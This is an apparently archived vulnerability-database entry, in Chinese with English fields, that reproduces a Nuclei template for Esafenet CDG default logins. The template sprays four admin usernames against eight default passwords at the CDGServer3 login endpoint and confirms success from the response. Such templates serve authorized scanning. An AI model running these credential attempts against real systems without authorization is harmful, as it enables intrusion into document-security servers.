---
title: 'esafenet-cdg-default-login: Esafenet CDG - Default Login'
cve: ''
severity: 高危
type: ''
vendor: esafenet
product: Esafenet CDG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/esafenet-cdg-default-login.yaml
biupoc_url: https://poc.biu.life/ti/bV5Rd2rPNUB2K-N9PXQ783xtA2jPpkzr7vNbRUYrVDF0PJDSNm2tRtIyNGc3FhqnPkNEq8pAxBs6lCx4qlQHiGjNWzw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/esafenet-cdg-default-login.yaml
- https://s4e.io/tools/esafenet-cdg-default-login-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/7094
---

# esafenet-cdg-default-login: Esafenet CDG - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bV5Rd2rPNUB2K-N9PXQ783xtA2jPpkzr7vNbRUYrVDF0PJDSNm2tRtIyNGc3FhqnPkNEq8pAxBs6lCx4qlQHiGjNWzw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Esafenet CDG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Esafenet electronic document security management system default credentials were discovered.

## PoC

```yaml
id: esafenet-cdg-default-login

info:
  name: Esafenet CDG - Default Login
  author: chesterblue
  severity: high
  description: |
    Esafenet electronic document security management system default  credentials were discovered.
  classification:
    cpe: cpe:2.3:a:esafenet:cdg:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 32
    vendor: esafenet
    product: cdg
    fofa-query: esafenet
  tags: esafenet,cdg,default-login,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/CDGServer3/SystemConfig"

    headers:
      content-type: application/x-www-form-urlencoded

    body: "command=Login&help=null&verifyCodeDigit=dfd&name={{username}}&pass={{password}}"
    attack: clusterbomb
    payloads:
      username:
        - "systemadmin"
        - "configadmin"
        - "secadmin"
        - "docadmin"
      password:
        - "Est@Spc820"
        - "12345678"
        - "123456"
        - "Est@Spc2018"
        - "Est@Spc2019"
        - "Est@Spc2020"
        - "Est@Spc2021"
        - "Est@Spc2022"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "est.connection.url"

      - type: regex
        part: body
        regex:
          - "(127\\.0\\.0\\.1)|(localhost)(192\\.168|10\\.|172\\.(1[6-9]|2\\d|3[01]))\\.\\d{1,3}\\.\\d{1,3}"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205cc568774c93f4856179949f33426381356d2740cfe6381a66a8e5fa2ffb622a022100af2b687281f958861aab3089f4099816a06184c2f36c6dc5a8e42c63da906250:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_esafenet-cdg-default-login-esafenet-cdg-default-login.yaml`](../../pocs/2025/2025_esafenet-cdg-default-login-esafenet-cdg-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/esafenet-cdg-default-login.yaml
- https://s4e.io/tools/esafenet-cdg-default-login-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/7094
